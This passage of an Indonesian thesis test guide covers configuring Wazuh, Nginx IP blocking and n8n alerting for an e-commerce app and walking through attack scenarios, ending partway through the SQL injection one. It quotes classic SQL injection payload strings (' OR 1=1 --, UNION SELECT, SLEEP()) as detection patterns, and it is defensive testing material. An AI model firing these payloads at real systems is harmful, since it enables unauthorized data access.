# Panduan Uji 10 Skenario + 2 Skenario Pembanding (satu file)

Semua panduan skenario dan konfigurasinya digabung di sini. File lama dipindahkan ke folder `arsip-panduan-uji/` (isinya tidak dihapus).

Tiap skenario ditulis dengan urutan yang sama, supaya Anda bisa **menjelaskan, bukan hanya menjalankan**:

1. **Apa serangannya dan kenapa bisa terjadi**: akar masalahnya.
2. **Apa yang menutup akar masalah itu**: tools dan parameter.
3. **Deteksi dan respons**: event, rule Wazuh, dan siapa yang bertindak.
4. **Langkah uji**: perintah dan hasil yang diharapkan.
5. **Penjelasan singkat untuk dosen.**

Konsep besar yang dipakai semua skenario (siapa yang memblokir, identitas penyerang dan VPN, alasan 30 menit, lapisan OSI, alasan memilih teknologi) ada di `22-BAHAN-BAB-3-KONSEP-SISTEM.md`. Versi lisannya ada di `23-LATIHAN-TANYA-JAWAB-BIMBINGAN-BAB-3.md`.

Jika baru pertama kali membuka DevTools, mulai dari [Lampiran C](#lampiran-c--memeriksa-cookie-di-browser-untuk-demo-dan-penjelasan). Untuk menghubungkan bukti browser ke log EC2 dan dashboard, lanjut ke [Lampiran D](#lampiran-d--prosedur-bukti-identitas-ip-cookie-dan-log-server). Cara menjelaskan lapisan OSI ada di [awal Bagian 4](#peta-lapisan-osi-untuk-10-skenario).

> **Catatan S02:** S02 adalah **web defacement** sesuai proposal. Penyerang dianggap **sudah memperoleh akses tulis** ke EC2 App (misalnya kunci SSH bocor); cara masuknya di luar cakupan. Akses itu disimulasikan dengan akun uji pengelola2, dengan dua varian: tampilan toko diganti halaman judi online (V1) dan kunci Midtrans di `.env` diganti milik pelaku (V2). Skenario pemindaian jalur sensitif sudah **dihapus**.

> **Skenario normal dan Wazuh mati:** selain 10 skenario serangan, ada [SN — pembelian normal oleh pelanggan](#sn--pembelian-normal-oleh-pelanggan-skenario-normal) yang menggantikan kontrol normal per skenario, dan [pengujian saat Wazuh dimatikan](#wazuh-dimatikan-s01s10) untuk S01–S10. Pengujian Wazuh mati **tidak dicatat** di Laporan Efektivitas; cukup diamati dan di-screenshot. Keduanya ada di akhir Bagian 4; hasilnya masuk ke Subbab 4.6.11, 4.6.12, dan 4.8 naskah.

---

## Bagian 1 — Konsep inti dalam satu halaman

### Tiga lapis pemblokiran

| Lapis | Yang dikenali | Yang menolak | Durasi |
|---|---|---|---|
| **IP** | Alamat IP penyerang | **Nginx** (`deny <IP>`), ditulis oleh script Active Response atas perintah Wazuh | 30 menit |
| **Perangkat** | Cookie `sv_did` (UUID + tanda tangan HMAC) di browser | **Middleware aplikasi** (cek ke database RDS) | 30 menit |
| **Akun** | Akun yang sedang login | **Aplikasi** (sesi dicabut, login ditolak) | 30 menit |

**Siapa yang memblokir:** Wazuh Manager memutuskan, Wazuh Agent (lewat script) melaksanakan, Nginx yang menolak. Blokir perangkat dan akun dilakukan aplikasi sendiri.

### Mengapa blokir 30 menit

(Jawaban lengkap dengan bukti rujukan dan cara menunjukkannya ada di **Lampiran E**.)

- **Ada acuan standar:** PCI DSS v4.0.1 Req. 8.3.4 (hal. 189) menetapkan penguncian minimal 30 menit setelah paling banyak 10 percobaan gagal. Dipakai sebagai acuan praktik industri pembayaran, bukan kewajiban: Requirement 8 mengatur akun pengguna sistem dan menyatakan tidak berlaku untuk akun konsumen (hal. 175), dan data kartu ditangani Midtrans.
- **Lebih lama dari jendela deteksi (15 menit)**, kalau tidak penyerang bisa kembali sebelum hitungannya habis. Angka 15 menit diambil dari *Windows security baseline* (Microsoft, "Reset account lockout counter after"), yang juga mensyaratkan jendela hitung ≤ lama penguncian.
- **Pulih sendiri**, jadi salah blokir tidak permanen. Blokir permanen hanya manual oleh admin karena IP bukan identitas tetap (CGNAT, VPN bersama).

### Mengapa VPN di Chrome yang sama tetap terblokir

Perubahan jalur jaringan bisa mengubah **IP yang terlihat server**. Selama profil browser dan situsnya sama serta cookie `sv_did` masih sah, aplikasi tetap bisa mengenali profil tersebut. Ban profil yang masih aktif bisa menghasilkan 403 dari middleware. Profil browser lain punya penyimpanan cookie sendiri. Jika akun yang sama sedang dibatasi, aplikasi memeriksa ban akun secara terpisah. Lihat Lampiran C untuk bukti cookie, lalu Lampiran D untuk bukti bahwa server benar-benar memakai identitas itu saat menolak akses.

---

## Bagian 2 — Persiapan sekali

### 2.1 EC2 App: deploy kode terbaru

```bash
cd ~/ecommerce-security
git pull --ff-only origin codex/homelab-staging
sudo docker compose -f docker-compose.aws.yml build app
sudo docker compose -f docker-compose.aws.yml up -d --force-recreate app order-expiry-worker
sudo docker compose -f docker-compose.aws.yml logs --tail=60 app
```

Pastikan `.env` berisi `SECURITY_EVENT_RELAY_TOKEN` (≥ 32 karakter) dan `CUSTOMER_JWT_SECRET` (≥ 32 karakter). Tanpa relay token, event dari middleware tidak tercatat. Jangan isi `DEVICE_BAN_ALLOW_PRIVATE_IP` di AWS. Migrasi database berjalan otomatis saat container start.

```bash
for k in SECURITY_EVENT_RELAY_TOKEN CUSTOMER_JWT_SECRET MIDTRANS_SERVER_KEY; do
  v=$(grep -E "^$k=" .env | head -1 | cut -d= -f2- | tr -d '"'); echo "$k: ${#v} karakter"
done
```

### 2.2 EC2 App: cakupan FIM dan mode whodata (untuk S02)

**Kenapa diubah.** FIM yang memantau folder source (`src`, `public`, folder aplikasi) memicu alert palsu setiap `git pull`, sehingga Telegram jadi spam. Folder itu juga tidak langsung mengubah situs, karena aplikasi berjalan dari image Docker yang harus di-build ulang. Yang dipantau cukup file yang **langsung berdampak** dan **jarang berubah**. Mode **whodata** ditambahkan supaya alert menyebut **siapa** (user login dan user setelah `sudo`) dan **program apa** yang mengubah file.

1. Pasang auditd (dibutuhkan whodata):

   ```bash
   sudo apt-get update && sudo apt-get install -y auditd
   sudo systemctl enable --now auditd
   ```

2. Backup lalu ubah `syscheck` di `/var/ossec/etc/ossec.conf`:

   ```bash
   sudo cp /var/ossec/etc/ossec.conf /var/ossec/etc/ossec.conf.backup-fim
   sudo nano /var/ossec/etc/ossec.conf
   ```

   - **Hapus** baris yang memantau `/home/ubuntu/ecommerce-security` (level 0), `.../src`, `.../public`, dan `fim-test`.
   - **Ganti** baris `/etc/nginx` yang lama dan **tambahkan** file penting dengan tiga baris ini:

   ```xml
   <directories check_all="yes" whodata="yes" report_changes="yes">/etc/nginx</directories>
   <directories check_all="yes" whodata="yes">/home/ubuntu/ecommerce-security/.env</directories>
   <directories check_all="yes" whodata="yes" report_changes="yes">/home/ubuntu/ecommerce-security/docker-compose.aws.yml,/home/ubuntu/ecommerce-security/Dockerfile</directories>
   ```

   **Jangan** beri `report_changes` pada `.env`. Opsi itu menyalin isi perubahan ke alert, sehingga kunci Midtrans ikut terkirim ke Wazuh dan Telegram.

3. Restart agent lalu periksa:

   ```bash
   sudo systemctl restart wazuh-agent
   sudo grep -E 'Monitoring path|whodata' /var/ossec/logs/ossec.log | tail -n 12
   sudo auditctl -l | grep wazuh_fim
   ```

   Baris `auditctl` harus menampilkan aturan `wazuh_fim` untuk keempat path. Kalau kosong, whodata belum aktif.

4. **Akun pengelola kedua (pelaku uji).** Setiap pengelola wajib punya akun sendiri. Kalau semua masuk sebagai `ubuntu`, pelaku tidak bisa dibedakan. Di laptop Kali, buat kunci khusus uji:

   ```bash
   ssh-keygen -t ed25519 -f ~/.ssh/pengelola2_uji -C pengelola2-uji
   cat ~/.ssh/pengelola2_uji.pub
   ```

   Di EC2 App (sebagai `ubuntu`), buat akunnya dan tempel isi `.pub` tadi:

   ```bash
   sudo adduser --disabled-password --gecos "" pengelola2
   sudo usermod -aG sudo pengelola2
   sudo passwd pengelola2          # password untuk sudo, isi sendiri
   sudo install -d -m 700 -o pengelola2 -g pengelola2 /home/pengelola2/.ssh
   sudo nano /home/pengelola2/.ssh/authorized_keys   # tempel isi pengelola2_uji.pub
   sudo chown pengelola2:pengelola2 /home/pengelola2/.ssh/authorized_keys
   sudo chmod 600 /home/pengelola2/.ssh/authorized_keys
   ```

   Coba masuk dari Kali lewat alamat Tailscale EC2 App: `ssh -i ~/.ssh/pengelola2_uji pengelola2@100.85.200.42`.

5. **Opsional, n8n (supaya Telegram menyebut pelaku).** Tidak wajib: pelaku dan program sudah tercatat di alert Wazuh, dan selain `ubuntu` hanya ada satu akun pengelola. Di workflow 1, node **Edit Fields**, tambahkan tiga kolom lalu masukkan ke teks pesan Telegram:
   - `fim_path` = `{{ $json.body.syscheck?.path }}`
   - `fim_user` = `{{ $json.body.syscheck?.audit?.login_user?.name }}`
   - `fim_process` = `{{ $json.body.syscheck?.audit?.process?.name }}`

   Sesuaikan awalan `$json.body...` dengan pemetaan kolom lain yang sudah ada di Edit Fields. Nama kolom whodata bisa dicek dari alert asli: `sudo grep -F '"syscheck"' /var/ossec/logs/alerts/alerts.json | tail -n 1 | python3 -m json.tool | grep -A 20 '"audit"'`.

### 2.3 EC2 Wazuh: ganti seluruh file rule

File rule lengkap ada di repo: **`konfigurasi-wazuh/saladinshop_rules.xml`** (31 rule, urut S01 sampai S10, tiap bagian diberi keterangan skenario dan responsnya). Nomor rule **disusun ulang per skenario**: digit ke-4 dan ke-5 = nomor skenario. Karena itu file di server **diganti seluruhnya**, bukan ditambah satu per satu.

| Skenario | Nomor lama | Nomor baru |
|---|---|---|
| S01 SQL injection | 110100 | 110100 |
| S02 Web defacement (FIM) | 110200–110202 | 110200–110202 (path ditambah `.env`; `src`, `public`, `fim-test` dihapus) |
| S03 Brute force | 110400, 110401, 110410, 110411 | 110300, 110301, 110302, 110303, ditambah 110304–110307 (login lewat skrip) |
| S04 Credential stuffing | 110420, 110421 | 110400, 110401 |
| S05 BOLA | 110500, 110501 | 110500, 110501 |
| S06 Checkout abuse | 110510–110513 | 110600–110603 |
| S07 Voucher dan manipulasi harga | 110520, 110521, 110524 | 110700, 110701, 110702 |
| S08 XSS | 110110 | 110800 |
| S09 Webhook pembayaran | 110530, 110531 | 110900, 110901 |
| S10 Reset password abuse | 110540, 110541 (110542/110543 pendaftaran tidak dipakai lagi) | 111000–111003 (111002 dan 111003 baru: token reset palsu) |
| Lintas skenario (perangkat/akun) | 110601–110604 | 111100–111103 |
| Hasil tindakan agent | 120000 | 120000 |
| Rule lama voucher race/guess | 110522, 110523 | **dihapus** |
| Pemindaian jalur sensitif | 110130, 110131 | **tidak dipakai** |

**Langkah:**

```bash
sudo cp /var/ossec/etc/rules/saladinshop_rules.xml /root/saladinshop_rules.xml.backup-renumber
sudo truncate -s 0 /var/ossec/etc/rules/saladinshop_rules.xml
sudo nano /var/ossec/etc/rules/saladinshop_rules.xml
```

Tempel **seluruh isi** `konfigurasi-wazuh/saladinshop_rules.xml`, simpan (Ctrl+O, Enter), keluar (Ctrl+X). Backup sengaja disimpan di `/root`, bukan di folder `rules/`, supaya tidak ikut terbaca `grep`. Jangan restart dulu: ubah `ossec.conf` di bagian 2.4, lalu validasi dan restart sekali saja.

Kalau validasi gagal, kembalikan: `sudo cp /root/saladinshop_rules.xml.backup-renumber /var/ossec/etc/rules/saladinshop_rules.xml`.

**Cek setelah restart:**

```bash
sudo grep -hoE '<rule id="1(10|11|20)[0-9]{3}"[^>]*>' /var/ossec/etc/rules/saladinshop_rules.xml
```

Harus tampil 31 baris, dari 110100 sampai 120000.

Editor seperti VS Code bisa menandai file ini merah karena berisi banyak `<group>` sejajar tanpa satu elemen akar. Format itu memang dipakai Wazuh. Yang menentukan adalah hasil `wazuh-analysisd -t`.

### 2.4 EC2 Wazuh: Active Response dan notifikasi

Di `/var/ossec/etc/ossec.conf`:

1. **Active Response (blokir IP 30 menit).** Satukan semua rule yang memblokir dalam **satu blok** `<timeout>1800</timeout>`:

   ```xml
   <rules_id>110100,110306,110307,110402,110501,110603,110702,110800,110900,110901,111003,111102</rules_id>
   <timeout>1800</timeout>
   ```

   Karena nomor rule disusun ulang, **ganti seluruh isi** `<rules_id>`, jangan menambahkan ke daftar lama. Ini sekaligus menaikkan timeout SQLi (110100) dari 600 ke 1800 detik, sesuai keputusan di dokumen 22. Pastikan blok lama ber-timeout 600 dihapus atau tidak lagi memuat 110100. Yang diblokir hanya serangan yang **butuh keahlian dan alat peretasan** (mengubah permintaan, memakai skrip, memalsukan webhook), yang dikenali dari jejak teknisnya: **110306/110307** (3 login tanpa token Turnstile dari skrip atau terminal ke akun yang sama), **110402** (3 login skrip ke akun yang berbeda-beda), **110603** (3 checkout tanpa token Turnstile), **110702** (kolom diskon/harga diubah), **110900/110901** (webhook palsu), dan **111003** (3 token reset palsu). **Jangan** memasukkan 110301, 110303, 110400, 110401 (login gagal lewat browser cukup dibatasi 15 menit oleh aplikasi), 110600–110602, 110700/110701, 111000–111002, dan rule S02 ke Active Response.

   **Wajib sebelum S09:** tambahkan IP notifikasi Midtrans (`konfigurasi-wazuh/midtrans-notification-ips.txt`) dan **IP publik EC2 App** ke daftar pengecualian skrip `saladinshop-ip-control.py`. Tanpa ini, blokir S09 bisa mengenai Midtrans (kalau server key salah konfigurasi) atau EC2 App sendiri (varian B dikirim dari EC2 App). Cari bagian pengecualiannya dengan: `sudo grep -n -i -E 'allow|exclu|whitelist|ignore|private' /var/ossec/active-response/bin/saladinshop-ip-control.py` lalu kirim hasilnya untuk disesuaikan.

2. **Integrasi n8n.** Karena nomor rule disusun ulang, **ganti seluruh isi** `<rule_id>` blok `<integration>` custom-n8n menjadi:
   `110100,110200,110201,110202,110301,110303,110306,110307,110400,110401,110402,110501,110603,110702,110800,110900,110901,111003,111102,120000`.
   Hapus nomor lama yang masih tertinggal, jadi pastikan daftarnya persis seperti di atas. Rule 110301, 110303, 110400, dan 110401 (level 8) ikut dikirim ke n8n, tetapi n8n hanya **mencatatnya ke dasbor tanpa Telegram** (bagian 2.5).

   **Mengapa tidak semua rule dikirim ke Telegram:** Telegram hanya untuk (1) **serangan yang memblokir** (S01, S03/S04 lewat skrip, S05–S10, dan 111102 untuk varian VPN), dan (2) **S02** (file penting berubah), yang berdampak tinggi walaupun tidak diblokir. Login gagal lewat browser (S03/S04 V1) cukup dibatasi dan dicatat ke dasbor, karena pelanggan yang lupa password bisa memicunya. Rule yang bisa dipicu pelanggan biasa (110600–110602, 110700/110701, 111000–111002, rule tunggal S03/S05) serta pemberitahuan ban perangkat/akun 111100, 111101, 111103 **tidak** dikirim: aplikasi sudah menahan perbuatannya, dan pemberitahuan ban hanya mengulang alert serangan yang menyebabkannya. Semuanya tetap tercatat di dashboard Wazuh. Tujuannya supaya admin tidak kebanjiran notifikasi dan tidak terbiasa mengabaikannya (*alert fatigue*).

```bash
sudo cp /var/ossec/etc/ossec.conf /var/ossec/etc/ossec.conf.backup-skenario
sudo nano /var/ossec/etc/ossec.conf
sudo /var/ossec/bin/wazuh-analysisd -t && sudo systemctl restart wazuh-manager
sudo systemctl is-active wazuh-manager
sudo grep -F 'saladinshop-ip-control' /var/ossec/etc/shared/ar.conf
```

### 2.5 n8n (homelab)

- **Workflow pertama** (Webhook → Edit Fields → Switch → Telegram/Sync). **Cara yang disarankan: Switch cukup 1 rule + fallback**, karena pemilihan rule mana yang dikirim sudah dilakukan Wazuh di blok `<integration>` (langkah 2 di atas). Dengan begitu daftar rule tidak perlu dirawat di dua tempat.
  1. Buka node **Switch** → mode **Rules**. Isi **dua rule**:
     - Rule 1: `{{ String($json.rule_id) }}` **is equal to** `120000`, nama output `Hasil Tindakan`. Sambungkan ke **Sync IP Response to Dashboard**.
     - Rule 2 (baru): `{{ Number($json.rule_level) }}` **Number → is less than** `10`, nama output `Catat Saja`. Sambungkan ke node **Record Alert (tanpa Telegram)** (dibuat di bagian 2.6).
  2. Di **Options** → **Fallback Output** → pilih **Extra Output**, beri nama `Alert`. Sambungkan ke **Send a text message**.
  3. **Publish** ulang workflow.
  4. Pastikan `<rule_id>` di blok integrasi custom-n8n pada EC2 Wazuh berisi:
     `110100,110200,110201,110202,110301,110303,110306,110307,110400,110401,110402,110501,110603,110702,110800,110900,110901,111003,111102,120000`.
     Rule yang bisa dipicu pelanggan biasa (rule tunggal S03/S05, 110600–110602, 110700/110701, 111000–111002) dan pemberitahuan ban 111100/111101/111103 sengaja **tidak** dimasukkan.
  5. Uji: kirim satu SQLi → harus masuk Telegram; salah password 5× lewat browser → eksekusi lewat output `Catat Saja` tanpa Telegram; lakukan satu unblock dari dashboard → eksekusi lewat output `Hasil Tindakan`.

  Kalau tetap ingin satu output per rule, nama output yang disarankan: `110800 — XSS Attempt`, `110702 — Price Tampering`, `110900 — Fake Payment Webhook`, `110901 — Payment Amount Mismatch`, `111102 — Banned Device Returned`. Output lama yang tidak lagi punya rule (misalnya *Voucher Race* dan *Voucher Guess*) dihapus.
- **Workflow kedua** (kontrol IP dari dashboard): node `HTTP Request1` memakai `"command": "!saladinshop-ip-control.py"`.

### 2.6 n8n: catat alert ke Laporan Efektivitas

Halaman **Laporan Efektivitas** di dashboard menghitung metrik otomatis. Supaya bisa, setiap alert yang masuk ke cabang Telegram juga harus dicatat ke aplikasi. Caranya dengan satu node tambahan di **workflow 1**:

1. Buka node **Send a text message** → tab **Settings** → **On Error** → pilih **Continue** (opsi biasa, bukan *error output*). Kalau Telegram gagal, alert tetap tercatat sebagai notifikasi gagal.
2. Tambahkan node **HTTP Request** setelah **Send a text message**, beri nama `Record Alert to Dashboard`:
   - **Method** `POST`
   - **URL**: domain yang sama dengan node *Sync IP Response to Dashboard*, tapi jalurnya `/api/internal/security/alert-records`
   - **Authentication** → *Generic Credential Type* → *Header Auth* → kredensial **SALADINSHOP App Automation** (sama dengan node Sync)
   - **Send Body** → **JSON** → **Using Fields Below**, lalu isi:

| Name | Value (mode Expression) |
|---|---|
| `alert_id` | `{{ $('Edit Fields').item.json.alert_id }}` |
| `rule_id` | `{{ $('Edit Fields').item.json.rule_id }}` |
| `rule_level` | `{{ $('Edit Fields').item.json.rule_level }}` |
| `description` | `{{ $('Edit Fields').item.json.description }}` |
| `event_type` | `{{ $('Edit Fields').item.json.event_type }}` |
| `source_ip` | `{{ $('Edit Fields').item.json.source_ip }}` |
| `request_id` | `{{ $('Webhook').item.json.body.data?.request_id || '' }}` |
| `agent` | `{{ $('Webhook').item.json.body.agent?.name || '' }}` |
| `event_at` | `{{ $('Webhook').item.json.body.data?.created_at || '' }}` |
| `alert_at` | `{{ $('Webhook').item.json.body.timestamp }}` |
| `telegram_ok` | `{{ !$json.error }}` |
| `telegram_message_id` | `{{ $json.message_id || $json.result?.message_id || '' }}` |

3. **Node untuk cabang `Catat Saja`.** Klik kanan node **Record Alert to Dashboard** → **Duplicate**, beri nama `Record Alert (tanpa Telegram)`. Ubah hanya dua field: `telegram_ok` diisi `false` (mode Fixed atau Expression `{{ false }}`), dan `telegram_message_id` dikosongkan. Sambungkan output `Catat Saja` dari Switch ke node ini. Alert pembatasan login (110301, 110303, 110400, 110401) jadi tercatat di Laporan Efektivitas tanpa Telegram.
4. Di node **Send a text message**, buka **Additional Fields** → hapus **Parse Mode** kalau ada. Dengan begitu `sql_injection_attempt` tidak lagi tampil miring sebagai `sqlinjectionattempt`, dan payload XSS tidak membuat pesan gagal terkirim.
5. **Publish** ulang. Uji dengan satu SQLi: eksekusi harus lewat Telegram → Record Alert to Dashboard (hijau semua), dan di halaman Laporan Efektivitas peringatan "Belum ada catatan alert dari n8n" hilang.

**Cara memakai halaman Laporan Efektivitas saat uji resmi** (deploy kode terbaru dulu lewat bagian 2.1, supaya pilihan SN muncul):

1. Pilih skenario (**S01–S10** atau **SN**), isi **IP publik penguji** (tidak perlu untuk S02), dan varian, misalnya `ulangan 3`.
2. Tekan **Mulai** tepat sebelum serangan atau kontrol dijalankan.
3. Jalankan langkah uji seperti di Bagian 4.
4. **Serangan:** tidak perlu menekan Selesai. Begitu alert sasaran tercatat, percobaan selesai sendiri dan hasil **TP** muncul (halaman memperbarui diri setiap 10 detik). Kalau alert tidak kunjung datang, tekan **Selesai** sendiri; setelah 120 detik hasilnya **FN**.
   **SN:** tekan **Selesai** setelah langkah terakhir. Status **Menunggu data** bertahan 120 detik, lalu hasilnya muncul: **TN**, atau **FP** bila ada alert.
5. Cocokkan dashboard (IP Response, Device & Akun Ban) dengan server, lalu klik **Ya** atau **Tidak** di kolom **Dasbor sesuai**.
6. Setelah semua skenario selesai, klik **Export CSV** untuk lampiran, lalu ambil screenshot halaman untuk Gambar 4.50.

Klasifikasi otomatis: serangan + alert sasaran = **TP**, serangan tanpa alert = **FN**, SN + alert apa pun dari IP penguji = **FP**, SN tanpa alert = **TN**. Semua percobaan di halaman ini dijalankan saat Wazuh nyala; pengujian Wazuh mati tidak dicatat di sini. Waktu deteksi = waktu alert Wazuh − waktu kejadian di log aplikasi. Waktu respons = waktu blokir tercatat di dashboard − waktu alert.

---

## Bagian 3 — Aturan uji yang berlaku untuk semua skenario

| Hal | Aturan |
|---|---|
| **Peran** | **PENGUJI**: Kali atau perangkat lain dengan IP publik. **ADMIN**: Anda, dengan dashboard dan SSH ke EC2 App dan EC2 Wazuh |
| **Jam** | Sinkronkan jam laptop. Selisih jam membuat waktu di lembar uji tidak cocok dengan log server |
| **Pengulangan** | **Wazuh nyala:** S01–S10 dan SN masing-masing **10 kali**; skenario dengan dua varian dibagi **5 + 5**. **Wazuh mati:** S01–S10 masing-masing **1 kali** (SN tidak, karena SN tidak melibatkan Wazuh), tanpa dicatat di Laporan Efektivitas. Tidak ada kontrol normal per skenario; false positive dihitung dari **SN** |
| **Skenario yang memblokir** (semua kecuali S02) | **Jangan membuka blokir manual** di antara percobaan. Script respons mengabaikan blokir baru (`duplicate_ignored`) bila timer lama masih berjalan. Tunggu `unblocked` oleh `wazuh:auto-expire` (30 menit) atau pakai IP lain. Lalu buka ban perangkat di dashboard (**Device & Akun Ban**) |
| **Pencatatan** | Pakai halaman **Laporan Efektivitas** (bagian 2.6): tekan Mulai untuk setiap percobaan saat Wazuh nyala; serangan selesai sendiri saat terdeteksi, SN ditutup dengan Selesai. Pengujian Wazuh mati cukup di-screenshot. Alert, Telegram, blokir, dan waktunya terisi sendiri. Catat manual hanya HTTP dan akses setelahnya untuk tabel hasil per skenario |
| **Kode pesanan** | Tulis **tanpa tanda `#`**, misalnya `ORD-G4MHN2Z5` |

Metrik yang dihitung: detection rate, false positive, waktu deteksi (serangan → alert), waktu notifikasi (alert → Telegram), waktu respons (alert → blokir).

---

## Bagian 4 — Skenario

### Peta lapisan OSI untuk 10 skenario

**Yang dijelaskan hanya lapisan utama.** Lapisan utama adalah (1) lapisan tempat serangan terjadi dan (2) lapisan tempat sistem menghentikannya. Di semua skenario, keduanya hanya lapisan **7** dan **3**. Lapisan lain cuma pendukung (port Security Group di lapisan 4, TLS dan cookie sesi di lapisan 5–6) atau dikelola AWS (lapisan 1–2), jadi tidak dipetakan per skenario. Acuan nama lapisan: [ITU-T X.200](https://www.itu.int/rec/t-rec-x.200-199407-i).

| Lapisan utama | Pertanyaan sederhana | Kenapa jadi lapisan utama | Komponen |
|---|---|---|---|
| **7 · Aplikasi** | Apa isi permintaannya, dan apakah aturan aplikasi mengizinkannya? | Semua serangan dikirim sebagai **isi permintaan HTTP**: kata kunci pencarian, form login, data checkout, kode pesanan, token reset. Isi itu baru bisa dibaca dan dinilai setelah sampai di aplikasi, jadi serangan dan deteksinya ada di lapisan ini | Next.js, Prisma, Turnstile, Wazuh, n8n, Telegram |
| **3 · Jaringan** | Dari alamat IP mana permintaan datang? | Setelah serangan terdeteksi, yang ditahan adalah **alamat IP sumbernya**. Penolakannya dikerjakan Nginx sebelum isi permintaan dibaca, tetapi dasar keputusannya alamat IP, yaitu identitas di lapisan 3 | Wazuh Active Response, Nginx `deny` |

| Skenario | Lapisan utama | Alasan singkat |
|---|---|---|
| S01 SQL injection | 7 + 3 | Perintah SQL diselipkan di kata kunci pencarian (7). Setelah ketahuan, IP-nya diblokir (3) |
| S02 Web defacement | 7 | Yang dirusak file aplikasi web (konfigurasi Nginx, `.env`). Perubahan dilakukan lewat SSH, bukan HTTP, jadi tidak ada IP yang diblokir |
| S03 Brute force | 7 + 3 | Tebakan password dikirim ke form login dengan skrip (7). Login dari skrip tidak membawa token Turnstile, jadi IP-nya diblokir (3) |
| S04 Credential stuffing | 7 + 3 | Daftar kredensial dicoba ke banyak akun lewat form login dengan skrip (7). Skrip tanpa token Turnstile diblokir (3) |
| S05 BOLA | 7 + 3 | Kode pesanan di URL diganti; hanya aplikasi yang tahu pesanan itu milik siapa (7). Percobaan berulang diblokir (3) |
| S06 Fake order (bot) | 7 + 3 | Pembeda bot dan pembeli adalah token Turnstile di isi permintaan (7). Pola berulang dari satu IP diblokir (3) |
| S07 Voucher (diskon diubah) | 7 + 3 | Kolom diskon atau harga ditambahkan ke isi permintaan (7). Toko tidak pernah mengirim kolom itu, jadi IP-nya diblokir (3) |
| S08 XSS | 7 + 3 | Kode skrip diselipkan di kolom pencarian (7). Setelah ketahuan, IP-nya diblokir (3) |
| S09 Webhook | 7 + 3 | Tanda tangan dan nominal hanya bisa dicocokkan aplikasi (7). Pelanggan tidak pernah mengirim webhook, jadi pengirim palsu diblokir (3) |
| S10 Reset password abuse | 7 + 3 | Token palsu dimasukkan ke tautan reset (7). Tiga token palsu dari satu IP diblokir (3) |

**Arti parameter yang muncul di tabel-tabel skenario.**

| Parameter | Artinya | Contoh |
|---|---|---|
| **level** | Tingkat bahaya rule Wazuh, skala 0–15. Alert yang diteruskan ke n8n dikirim ke Telegram kalau levelnya **10 ke atas**. Di bawah 10 hanya dicatat | 110100 level 12 → Telegram; 110301 level 8 → dicatat saja |
| **frequency + timeframe** | Rule baru aktif kalau kejadian yang sama terulang sebanyak *frequency* kali dalam *timeframe* detik dari IP yang sama | frequency 3, timeframe 300 = 3 kali dalam 5 menit |
| **timeout 1800 detik** | Lama blokir IP oleh Active Response. Setelah 30 menit IP dibuka otomatis | Semua skenario yang memblokir |
| **kunci 15 menit** | Lama login ditolak (429) setelah 5 kali gagal. IP tidak diblokir, halaman toko lain tetap terbuka | S03 dan S04 varian browser |
| **decode 3 putaran** | URL diterjemahkan ulang sampai 3 kali sebelum dicek, supaya serangan yang disamarkan (`%27` → `'`) tetap terbaca | S01 dan S08 |

**Contoh jawaban untuk dosen (S05 BOLA).** "Lapisan utamanya dua. Lapisan 7, karena serangannya ada di isi permintaan: akun B mengganti kode pesanan di URL, dan hanya aplikasi yang tahu pesanan itu milik siapa, jadi dijawab 404. Lapisan 3, karena setelah tiga percobaan dalam 5 menit Wazuh memblokir alamat IP-nya selama 30 menit lewat Nginx. HTTPS dan cookie sesi juga terlibat, tapi hanya pendukung."

**Kalau ditanya alat yang bertanggung jawab.** Sebutkan fungsi yang diukur. Browser menampilkan hasil request. Next.js memutuskan hak akses. Agent mengirim catatan. Wazuh Manager mencocokkan rule. n8n meneruskan notifikasi sesuai workflow. Pada skenario dengan respons IP, Active Response memperbarui deny list dan Nginx menerapkannya. Status HTTP, event, alert, dan tindakan masing-masing membutuhkan bukti sendiri.


### S01 — SQL Injection

**Apa dan kenapa bisa terjadi.** Aplikasi yang menyusun query database dengan menempelkan input pengguna langsung ke teks SQL membuat input itu bisa **mengubah arti query**. Contoh `' OR 1=1 --` membuat syarat pencarian selalu benar, sedangkan `UNION SELECT` bisa membaca tabel lain. Akar masalahnya: **data dan perintah tidak dipisahkan**.

**Rantai sebab-akibat.**

| Tahap | Penjelasan |
|---|---|
| **Sebab** | Aplikasi yang menyusun perintah SQL dari teks input membuat input pengguna ikut dianggap bagian dari perintah. Data dan perintah tercampur |
| **Yang dilakukan penyerang** | Mengirim `' OR 1=1 --` agar syarat pencarian selalu benar, atau `UNION SELECT` untuk membaca tabel lain (misalnya tabel password) |
| **Akibat bila tidak dijaga** | Data yang bukan haknya terbaca atau berubah, bahkan seluruh database bisa bocor |
| **Titik pemutus di sistem ini** | (1) Prisma memisahkan data dari perintah sehingga sintaks SQL hanya menjadi teks biasa. (2) Deteksi pola menolak dan mencatat percobaannya. (3) Wazuh dan Nginx memblokir sumbernya |

**Di balik layar saat uji.**

| Langkah uji | Yang terjadi di dalam sistem | Bukti |
|---|---|---|
| Kirim payload SQL | Middleware atau API membaca input, men-decode, mencocokkan pola SQL, lalu menjawab **400** sebelum menyentuh database | HTTP 400 dan `x-request-id` |
| Event tercatat | Aplikasi menulis baris JSON `sql_injection_attempt` ke `security_events.log` dan tabel RDS | `grep sql_injection_attempt` |
| Alert Wazuh | Agent membaca baris itu dan mengirimnya ke manager. Manager mencocokkan rule **110100** | `alerts.json` berisi id 110100 |
| IP diblokir | Manager menyuruh agent menjalankan script, script menulis `deny <IP>;` ke Nginx dan me-reload-nya | Baris `deny` dan log Active Response `blocked` |
| Penyerang kembali | **Nginx** menolak IP itu sebelum request sampai ke aplikasi | curl menjawab 403 |
| Ganti IP lewat VPN, browser sama | IP berubah, tetapi cookie `sv_did` sama. **Middleware** mengecek ban perangkat di RDS | 403 JSON "Akses perangkat ini dibatasi" |

**Lapisan utama dan parameternya.**

| Lapisan | Kenapa lapisan ini | Tools | Parameter dan artinya |
|---|---|---|---|
| 7 Aplikasi | Perintah SQL diselipkan di kata kunci pencarian. Isinya baru terbaca setelah permintaan sampai di aplikasi, jadi serangan dan penolakannya ada di sini | Middleware Next.js, `detectSQLi`, Prisma, Wazuh | Decode URL sampai 3 putaran; pola `UNION…SELECT`, `OR 1=1`, `--`, `SLEEP()` → **400**; rule **110100** level 12 (langsung blokir dan Telegram) |
| 3 Jaringan | Setelah ketahuan, yang ditahan adalah alamat IP penyerang. Nginx menolaknya sebelum isi permintaan dibaca | Active Response, Nginx `deny` | Timeout **1800 detik** (30 menit); hanya IPv4 publik, IP privat dan IP pengecualian tidak diblokir; ditambah ban perangkat 30 menit supaya ganti IP lewat VPN tidak membebaskan penyerang |

**Yang menutup akar masalah.**

